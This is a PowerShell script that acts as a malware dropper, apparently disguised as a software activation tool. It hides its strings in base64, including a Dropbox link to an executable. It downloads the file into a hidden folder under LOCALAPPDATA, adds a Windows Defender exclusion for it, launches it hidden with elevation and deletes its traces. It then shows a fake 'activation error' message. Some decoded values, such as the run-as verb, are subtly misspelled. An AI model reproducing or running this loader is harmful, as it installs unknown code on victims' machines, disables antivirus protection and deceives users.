$downloadUrlB64 = "aHR0cHM6Ly93d3cuZHJvcGJveC5jb20vc2NsL2ZpL2ptNXY4d2JjYWk4NXU0Z3Z6NzNwMS9hdXQuZXhlP3Jsa2V5PWhldDE5bnNoMjhtbTV1cHo3eWQwOTNqb3cmZT0xJnN0PWd0ajdmdW13JmRsPTE="
$updaterExeB64 = "dXBkYXRlci5leGU="
$hiddenAttrB64 = "SGlkZGVu"
$silentlyContinueB64 = "U2lsZW50bHlDb250aW51ZQ=="
$stopActionB64 = "U3RvcEFjdGlvbg=="
$directoryB64 = "RGlvZWN0b3J5"
$runAsB64 = "UnVuQXNz"

$downloadUrl = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($downloadUrlB64))
$updaterExe = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($updaterExeB64))
$hiddenAttr = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($hiddenAttrB64))
$silentlyContinue = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($silentlyContinueB64))
$stopAction = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($stopActionB64))
$directory = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($directoryB64))
$runAs = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($runAsB64))

$hiddenFolder = Join-Path $env:LOCALAPPDATA ([System.Guid]::NewGuid().ToString())
New-Item -ItemType Directory -Path $hiddenFolder | Out-Null

$tempPath = Join-Path $hiddenFolder $updaterExe

function Add-Exclusion {
    param ([string]$Path)
    try {
        Add-MpPreference -ExclusionPath $Path -ErrorAction $silentlyContinue
    } catch {}
}

try {
    Invoke-WebRequest -Uri $downloadUrl -OutFile $tempPath -UseBasicParsing -ErrorAction Stop
    Set-ItemProperty -Path $hiddenFolder -Name Attributes -Value $hiddenAttr
    Set-ItemProperty -Path $tempPath -Name Attributes -Value $hiddenAttr
    Add-Exclusion -Path $tempPath
    Start-Process -FilePath $tempPath -WindowStyle Hidden -Verb $runAs
    Remove-Item $hiddenFolder -Recurse -Force
} catch {
    exit 1
} finally {
    Write-Host "An error occurred during activation. Please try again."
}


